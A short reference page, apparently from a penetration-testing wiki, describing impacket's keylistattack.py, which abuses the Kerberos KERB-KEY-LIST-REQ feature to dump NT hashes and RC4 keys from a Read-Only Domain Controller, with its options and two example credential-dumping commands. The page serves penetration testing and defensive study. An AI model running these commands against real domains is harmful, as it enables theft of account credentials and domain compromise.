---
authors: ShutdownRepo
category: impacket
---

# keylistattack.py

[keylistattack.py](https://github.com/fortra/impacket/blob/master/examples/keylistattack.py) performs the **KERB-KEY-LIST-REQ** attack to dump account secrets (RC4 keys / NT hashes) from a (Read-Only) Domain Controller without running any code on it. It abuses a KDC feature meant to let RODCs retrieve keys, and is particularly useful against RODCs whose krbtgt account the attacker controls.

## Common options

<!--@include: ./_auth-options.md-->

## Specificities

The positional argument is either `[[domain/]username[:password]@]<KDC>` to authenticate and enumerate users over SMB, or the literal `LIST` to drive the attack from a supplied target list instead.

* `-rodcNo`: the RODC krbtgt account number.
* `-rodcKey`: the AES key of the RODC krbtgt account.
* `-full`: run against all domain users (noisy).
* `-t` / `-tf`: target a single `username[:rid]` / a file of them (with `LIST`).
* `-domain`, `-kdc`, `-domain-sid`: context used with `LIST` (the domain SID is otherwise obtained via SAMR; supply it against PAC-hardened DCs).
* `-target-ip`: target IP override.

```bash
# Dump keys via a controlled RODC's krbtgt
keylistattack.py -rodcNo "-50001" -rodcKey "<AES_key>" -full "DOMAIN/user:password@RODC_HOST"

# Target specific users from a list without SMB enumeration
keylistattack.py LIST -domain "DOMAIN.LOCAL" -kdc "DC_HOST" -tf targets.txt -rodcNo "-50001" -rodcKey "<AES_key>"
```
